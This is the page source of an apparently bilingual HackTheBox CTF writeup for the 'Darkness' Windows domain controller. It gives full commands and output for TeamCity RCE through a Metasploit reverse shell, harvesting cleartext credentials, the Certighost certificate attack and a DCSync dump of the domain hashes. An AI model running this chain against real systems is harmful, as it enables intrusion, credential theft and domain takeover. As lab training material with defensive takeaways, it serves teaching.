import Image from "next/image";
import { Terminal, Search, Server, Key, Shield, Network } from "lucide-react";
import { PageHeader } from "@/components/PageHeader";
import { SpoilerWrapper } from "@/components/SpoilerWrapper";

import { T } from "@/components/T";
function CodeBlock({
  children,
  title,
  result,
}: {
  children: string;
  title?: React.ReactNode;
  result?: boolean;
}) {
  const label = result ? <T fr="Résultat" en="Output" /> : title;
  return (
    <div className="my-4">
      {label && (
        <p className={`mb-1 text-xs font-mono ${result ? "text-primary" : "text-muted-foreground"}`}>
          {label}
        </p>
      )}
      <pre className="overflow-x-auto rounded-lg border border-border bg-card p-4 font-mono text-sm text-muted-foreground">
        <code className="whitespace-pre">{children}</code>
      </pre>
    </div>
  );
}

const c = "rounded bg-muted px-1";

export const metadata = {
  title: "Darkness | Writeup HTB | 0xbbuddha",
  description:
    "Writeup of Darkness (HackTheBox, Easy, Windows): a hidden TeamCity vhost found in AD DNS, unauthenticated RCE with CVE-2026-63077, cleartext deploy credentials in a build config, then Certighost (CVE-2026-54121) to get the DC01$ hash and DCSync the domain.",
};

export default function WriteupDarknessPage() {
  return (
    <div className="mx-auto max-w-4xl px-4 py-8 sm:px-6 lg:px-10 lg:py-10">
      <PageHeader
        eyebrow="Writeup"
        title="Darkness"
        description={<T fr="Un DC Windows Server 2025 qui cache un TeamCity derrière un enregistrement DNS AD. RCE non authentifiée sur l'agent polling, des identifiants de déploiement en clair dans la config d'un build, puis Certighost pour récupérer le hash de DC01$ et faire un DCSync." en="A Windows Server 2025 DC hiding a TeamCity behind an AD DNS record. Unauthenticated RCE through agent polling, cleartext deploy credentials in a build config, then Certighost to get the DC01$ hash and DCSync the domain." />}
        breadcrumbs={[
          { label: "README", href: "/" },
          { label: "Writeups", href: "/writeups" },
          { label: "Darkness" },
        ]}
        stats={[
          { label: <T fr="Plateforme" en="Platform" />, value: "HackTheBox" },
          { label: <T fr="Difficulté" en="Difficulty" />, value: "Easy" },
          { label: "OS", value: "Windows" },
          { label: "Date", value: "2026-12-23" },
        ]}
        logo={{ src: "/htb-darkness.png", alt: "Darkness HTB machine avatar" }}
      />

      <SpoilerWrapper
        machineName="Darkness"
        unlockCodeHash="601dbcbd1c686dc0d0f3824b5afbba589541f6a3e9a498de08fb5ff5c26ce425"
      >
      <article className="mt-8 space-y-10">
        <section className="rounded-lg border border-border bg-card p-6">
          <h3 className="font-mono font-semibold text-primary"><T fr={<>Vue d&apos;ensemble</>} en={<>Overview</>} /></h3>
          <ul className="mt-2 list-inside list-disc space-y-1 text-sm text-muted-foreground">
            <li><T fr={<>Cible : <code className={c}>10.129.8.0</code>, domaine <code className={c}>darkness.htb</code>, DC <code className={c}>DC01</code>.</>} en={<>Target: <code className={c}>10.129.8.0</code>, domain <code className={c}>darkness.htb</code>, DC <code className={c}>DC01</code>.</>} /></li>
            <li><T fr={<>Chemin : dump DNS LDAP &rarr; TeamCity &rarr; CVE-2026-63077 &rarr; <code className={c}>svc_teamcity</code> &rarr; creds en clair &rarr; <code className={c}>l.dustiness</code> &rarr; Certighost &rarr; <code className={c}>DC01$</code> &rarr; DCSync &rarr; <code className={c}>Administrator</code>.</>} en={<>Path: LDAP DNS dump &rarr; TeamCity &rarr; CVE-2026-63077 &rarr; <code className={c}>svc_teamcity</code> &rarr; cleartext creds &rarr; <code className={c}>l.dustiness</code> &rarr; Certighost &rarr; <code className={c}>DC01$</code> &rarr; DCSync &rarr; <code className={c}>Administrator</code>.</>} /></li>
            <li><T fr={<>user.txt et root.txt sont masqués (règle du site + ToS HTB).</>} en={<>user.txt and root.txt are masked (site rule + HTB ToS).</>} /></li>
          </ul>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<><Terminal className="size-5 text-primary" /> 1. Reconnaissance</>} en={<><Terminal className="size-5 text-primary" /> 1. Reconnaissance</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>Profil classique de contrôleur de domaine : DNS, Kerberos, LDAP, SMB, WinRM, plus un IIS sur le 80 qui redirige vers <code className={c}>darkness.htb</code>. Noter le décalage d&apos;horloge de presque 8h, il servira plus tard pour Kerberos.</>} en={<>A classic domain controller profile: DNS, Kerberos, LDAP, SMB, WinRM, plus an IIS on port 80 that redirects to <code className={c}>darkness.htb</code>. Note the clock skew of almost 8 hours, it matters later for Kerberos.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`export TARGET=10.129.8.0
nmap -Pn -sCV $TARGET -T5`}
          </CodeBlock>
          <CodeBlock result>
{`PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-title: Did not follow redirect to http://darkness.htb/
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: DARKNESS.HTB)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: DARKNESS.HTB)
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: DARKNESS.HTB)
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: DARKNESS.HTB)
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: Host: DC01; OS: Windows

Host script results:
|_clock-skew: 7h59m59s`}
          </CodeBlock>
          <CodeBlock>
{`echo "$TARGET darkness.htb dc01.darkness.htb" | sudo tee -a /etc/hosts`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<><Search className="size-5 text-primary" /> 2. Session anonyme et dump DNS</>} en={<><Search className="size-5 text-primary" /> 2. Anonymous session and DNS dump</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>Le bind LDAP anonyme passe, mais ne renvoie aucun utilisateur. Côté SMB, la null session est acceptée mais l&apos;accès à <code className={c}>srvsvc</code> est refusé, donc pas de liste de partages.</>} en={<>The anonymous LDAP bind works but returns no users. On SMB the null session is accepted, but access to <code className={c}>srvsvc</code> is denied, so no share listing.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`gf ldap $TARGET -u '' -p '' --users
gf smb $TARGET -u '' -p '' --shares`}
          </CodeBlock>
          <CodeBlock result>
{`LDAP  10.129.8.0  389  DC01  [+] DARKNESS.HTB\\:
[>] Users (0):
SMB   10.129.8.0  445  DC01  [+] DARKNESS.HTB\\:  DC01 │ Windows Server 2025 │ SMB v3.1.1 │ signing:on │ null:allowed
[-] [SMB] Shares: ... failed to open named pipe "srvsvc": NT_STATUS_ACCESS_DENIED (0xc0000022)`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>En revanche, la zone DNS intégrée à l&apos;AD est lisible en anonyme. Un enregistrement sort du lot : <code className={c}>devops-portal</code>, qui pointe sur 127.0.0.1. Le site n&apos;est donc pas annoncé à l&apos;extérieur, mais IIS le sert quand même si on envoie le bon Host.</>} en={<>The AD-integrated DNS zone, however, is readable anonymously. One record stands out: <code className={c}>devops-portal</code>, pointing to 127.0.0.1. The site isn&apos;t advertised externally, but IIS still serves it if we send the right Host header.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`gf ldap $TARGET -u '' -p '' --dns-dump`}
          </CodeBlock>
          <CodeBlock result>
{`[>] DNS Records (20):
  ├── DARKNESS.HTB                             A      10.129.8.0
  ├── _msdcs.DARKNESS.HTB                      NS     win-10087meu94d.darkness.htb
  ├── dc01.DARKNESS.HTB                        A      10.129.8.0
  ...
  └── devops-portal.DARKNESS.HTB               A      127.0.0.1`}
          </CodeBlock>
          <CodeBlock>
{`echo "$TARGET devops-portal.darkness.htb" | sudo tee -a /etc/hosts`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<><Server className="size-5 text-primary" /> 3. TeamCity : CVE-2026-63077</>} en={<><Server className="size-5 text-primary" /> 3. TeamCity: CVE-2026-63077</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>Le vhost héberge un JetBrains TeamCity, et la page de login affiche directement sa version : <strong>2026.1.2 (build 222647)</strong>.</>} en={<>The vhost runs JetBrains TeamCity, and the login page shows its version right away: <strong>2026.1.2 (build 222647)</strong>.</>} /></p>
          <figure className="mt-5">
            <Image
              src="/darkness-teamcity.png"
              alt="TeamCity login page showing version 2026.1.2"
              width={920}
              height={690}
              className="rounded-lg border border-border"
            />
            <figcaption className="mt-2 text-xs text-muted-foreground"><T fr={<>La page de login de <code className={c}>devops-portal.darkness.htb</code> donne la version exacte.</>} en={<>The <code className={c}>devops-portal.darkness.htb</code> login page gives away the exact version.</>} /></figcaption>
          </figure>
          <p className="mt-4 text-muted-foreground"><T fr={<>Cette version est vulnérable à <a className="text-primary underline" href="https://github.com/sfewer-r7/CVE-2026-63077/">CVE-2026-63077</a> : on enregistre un faux build agent sans authentification, puis on envoie un payload de désérialisation XStream qui dépose une JSP. Le module Metasploit fait tout, cible <em>Windows Command</em>.</>} en={<>This version is vulnerable to <a className="text-primary underline" href="https://github.com/sfewer-r7/CVE-2026-63077/">CVE-2026-63077</a>: register a fake build agent without authentication, then send an XStream deserialization payload that drops a JSP. The Metasploit module does it all, with the <em>Windows Command</em> target.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`msfconsole -q -x 'use exploit/multi/http/jetbrains_teamcity_rce_cve_2026_63077; set TARGET "Windows Command"; set RHOST devops-portal.darkness.htb; set RPORT 80; set LHOST tun0; set LPORT 6969; run'`}
          </CodeBlock>
          <CodeBlock result>
{`[*] Started reverse TCP handler on 10.10.14.135:6969
[+] The target appears to be vulnerable. JetBrains TeamCity 2026.1.2 (build 222647) detected.
[*] Registering a TeamCity build agent
[*] Sending the XStream deserialization payload
[*] Requesting the JSPWS payload at /jZ0CWG3Ndcc.jspws
[+] The JSPWS payload was executed successfully
[*] Meterpreter session 1 opened (10.10.14.135:6969 -> 10.129.8.0:53097)

meterpreter > getuid
Server username: DARKNESS\\svc_teamcity`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<><Key className="size-5 text-primary" /> 4. Identifiants dans la config TeamCity</>} en={<><Key className="size-5 text-primary" /> 4. Credentials in the TeamCity config</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>Les paramètres de build TeamCity sont stockés en XML dans le data directory. Un <code className={c}>findstr</code> sur les variables d&apos;environnement (<code className={c}>env.</code>) sort un <code className={c}>DEPLOY_CREDS</code> en clair, présent deux fois (dont une fois dans un projet à la corbeille).</>} en={<>TeamCity build parameters are stored as XML in the data directory. A <code className={c}>findstr</code> on environment variables (<code className={c}>env.</code>) turns up a cleartext <code className={c}>DEPLOY_CREDS</code>, present twice (once in a trashed project).</>} /></p>
          <CodeBlock title={<T fr="Commande (shell svc_teamcity)" en="Command (svc_teamcity shell)" />}>
{`findstr /s /i /n /c:"env." "C:\\ProgramData\\JetBrains\\TeamCity\\config\\*"`}
          </CodeBlock>
          <CodeBlock result>
{`...\\projects\\PlatformEngineering\\buildTypes\\PlatformEngineering_Engineering.xml:18:
    <param name="env.DEPLOY_CREDS" value="DARKNESS\\l.dustiness:k7m3np9qx2vw" spec="text" />
...\\_trash\\CrusaderGuild.project1\\buildTypes\\CrusaderGuild_QuestBoard.xml:22:
    <param name="env.DEPLOY_CREDS" value="DARKNESS\\l.dustiness:k7m3np9qx2vw" spec="text" />`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>Les identifiants sont valides sur le domaine, et <code className={c}>l.dustiness</code> a accès à WinRM.</>} en={<>The credentials are valid on the domain, and <code className={c}>l.dustiness</code> has WinRM access.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`nxc winrm $TARGET -u 'l.dustiness' -p 'k7m3np9qx2vw'`}
          </CodeBlock>
          <CodeBlock result>
{`WINRM  10.129.8.0  5985  DC01  [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DARKNESS.HTB)
WINRM  10.129.8.0  5985  DC01  [+] DARKNESS.HTB\\l.dustiness:k7m3np9qx2vw (Pwn3d!)`}
          </CodeBlock>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`evil-winrm-go -psrp -i "$TARGET" -u l.dustiness -p 'k7m3np9qx2vw'
type ..\\Desktop\\user.txt`}
          </CodeBlock>
          <CodeBlock title="user.txt">
{`REDACTED`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<><Shield className="size-5 text-primary" /> 5. Élévation : Certighost (CVE-2026-54121)</>} en={<><Shield className="size-5 text-primary" /> 5. Privesc: Certighost (CVE-2026-54121)</>} /></h2>
          <p className="text-muted-foreground"><T fr={<><code className={c}>whoami /priv</code> montre <strong>SeMachineAccountPrivilege</strong> : l&apos;utilisateur peut créer des comptes machine. Une AD CS est en place (<code className={c}>DARKNESS-CA</code>) et le template <strong>Machine</strong> est ouvert en enrôlement à <code className={c}>Domain Computers</code>.</>} en={<><code className={c}>whoami /priv</code> shows <strong>SeMachineAccountPrivilege</strong>: the user can create machine accounts. AD CS is deployed (<code className={c}>DARKNESS-CA</code>) and the <strong>Machine</strong> template is enrollable by <code className={c}>Domain Computers</code>.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`certipy find -u 'l.dustiness@darkness.htb' -p 'k7m3np9qx2vw' -dc-ip $TARGET -stdout`}
          </CodeBlock>
          <CodeBlock result>
{`    Template Name                       : Machine
    Certificate Authorities             : DARKNESS-CA
    Enabled                             : True
    Client Authentication               : True
    Certificate Name Flag               : SubjectAltRequireDns
                                          SubjectRequireDnsAsCn
    Requires Manager Approval           : False
    Schema Version                      : 1
    [+] User Enrollable Principals      : DARKNESS.HTB\\Domain Computers`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>Ce combo (création de machine + template Machine + PKINIT) suffit pour <a className="text-primary underline" href="https://github.com/aniqfakhrul/CVE-2026-54121">Certighost</a>. Le PoC crée un compte machine, monte un faux LSA et un faux LDAP de notre côté, puis demande un certificat Machine que la CA émet au nom de <code className={c}>DC01$</code>. Une authentification PKINIT avec ce certificat donne le hash NT du DC.</>} en={<>This combo (machine creation + Machine template + PKINIT) is enough for <a className="text-primary underline" href="https://github.com/aniqfakhrul/CVE-2026-54121">Certighost</a>. The PoC creates a machine account, runs a rogue LSA and LDAP server on our side, then requests a Machine certificate that the CA issues for <code className={c}>DC01$</code>. PKINIT with that certificate yields the DC&apos;s NT hash.</>} /></p>
          <p className="text-muted-foreground"><T fr={<>Avant ça, il faut se caler sur l&apos;horloge du DC (8h d&apos;écart), sinon Kerberos refuse tout.</>} en={<>Before that, sync with the DC clock (8 hours off), otherwise Kerberos rejects everything.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`nihil-ntp "$TARGET"
python3 certighost.py -d DARKNESS.HTB -u l.dustiness -p 'k7m3np9qx2vw' --dc-ip "$TARGET"`}
          </CodeBlock>
          <CodeBlock result>
{`[*] Connecting to LDAPS
[*] Detecting infrastructure
    DC: 10.129.8.0 | CA: DARKNESS-CA (10.129.8.0)
    Target: DC01$ | SID: S-1-5-21-1152179935-589108180-1989892463-1000
[*] Creating computer: GHOSTAGGMKDME$
[*] Starting rogue servers (LSA:445 + LDAP:389)
[*] Requesting certificate (template=Machine, cdc=10.10.14.135)
    Saved: dc01.pfx
[*] PKINIT as DC01$
[*] Got hash for DC01$:
    DC01$:aad3b435b51404eeaad3b435b51404ee:cca8262586dc7ff885cb26a866a2dd6b
    ccache: dc01.ccache
[*] GGWP`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<><Key className="size-5 text-primary" /> 6. DCSync et Administrator</>} en={<><Key className="size-5 text-primary" /> 6. DCSync and Administrator</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>Le compte machine d&apos;un DC a les droits de réplication : avec son hash, on fait un DCSync et on récupère le hash NT d&apos;Administrator.</>} en={<>A DC machine account has replication rights: with its hash we DCSync and grab the Administrator NT hash.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`secretsdump.py -just-dc-ntlm -hashes ':cca8262586dc7ff885cb26a866a2dd6b' -dc-ip "$TARGET" "DARKNESS.HTB/DC01\\$@$TARGET"`}
          </CodeBlock>
          <CodeBlock result>
{`[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:REDACTED:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:c150d6e33283d8a2df44a99073faeb86:::
DARKNESS.HTB\\svc_teamcity:1603:aad3b435b51404eeaad3b435b51404ee:8bbb86496e21b06824573f1350622f8e:::
darkness.htb\\l.dustiness:2101:aad3b435b51404eeaad3b435b51404ee:a680d9c9fe19796a4f5641303818bf10:::
DC01$:1000:aad3b435b51404eeaad3b435b51404ee:cca8262586dc7ff885cb26a866a2dd6b:::
GHOSTAGGMKDME$:11101:aad3b435b51404eeaad3b435b51404ee:9d65c52416a70721dc06e147d395ec3e:::`}
          </CodeBlock>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`evil-winrm-go -psrp -i "$TARGET" -u Administrator -H "$NT_HASH"
type ..\\Desktop\\root.txt`}
          </CodeBlock>
          <CodeBlock title="root.txt">
{`REDACTED`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<><Network className="size-5 text-primary" /> 7. La chaîne en un coup d&apos;œil</>} en={<><Network className="size-5 text-primary" /> 7. The chain in one view</>} /></h2>
          <CodeBlock>
{`anonymous LDAP --dns-dump  ─▶  devops-portal.darkness.htb (TeamCity 2026.1.2)
      │  CVE-2026-63077 (fake agent + XStream)
      ▼
  svc_teamcity  ─▶  env.DEPLOY_CREDS in cleartext       => l.dustiness (WinRM, user.txt)
      │  SeMachineAccountPrivilege + template Machine
      ▼
  Certighost (CVE-2026-54121)  ─▶  PKINIT as DC01$       => DC01$ NT hash
      │  DCSync
      ▼
  Administrator (pass-the-hash WinRM)                    => root.txt`}
          </CodeBlock>
        </section>

        <section className="rounded-lg border border-border bg-card p-6">
          <h3 className="font-mono font-semibold text-primary"><T fr={<>À retenir</>} en={<>Takeaways</>} /></h3>
          <ul className="mt-2 list-inside list-disc space-y-1 text-sm text-muted-foreground">
            <li><T fr={<>Quand le LDAP anonyme ne donne pas d&apos;utilisateurs, la zone DNS de l&apos;AD peut quand même révéler des vhosts internes.</>} en={<>When anonymous LDAP gives no users, the AD DNS zone can still leak internal vhosts.</>} /></li>
            <li><T fr={<>Les paramètres <code className={c}>spec=&quot;text&quot;</code> de TeamCity sont stockés en clair. Les secrets doivent passer en type <code className={c}>password</code>, et la corbeille <code className={c}>_trash</code> garde les vieux projets.</>} en={<>TeamCity <code className={c}>spec=&quot;text&quot;</code> parameters are stored in cleartext. Secrets belong in the <code className={c}>password</code> type, and the <code className={c}>_trash</code> folder keeps old projects around.</>} /></li>
            <li><T fr={<>Un <code className={c}>MachineAccountQuota</code> non nul plus un template Machine ouvert suffit pour Certighost : passer le quota à 0 casse la chaîne.</>} en={<>A non-zero <code className={c}>MachineAccountQuota</code> plus an open Machine template is all Certighost needs: setting the quota to 0 breaks the chain.</>} /></li>
          </ul>
        </section>
      </article>
      </SpoilerWrapper>
    </div>
  );
}
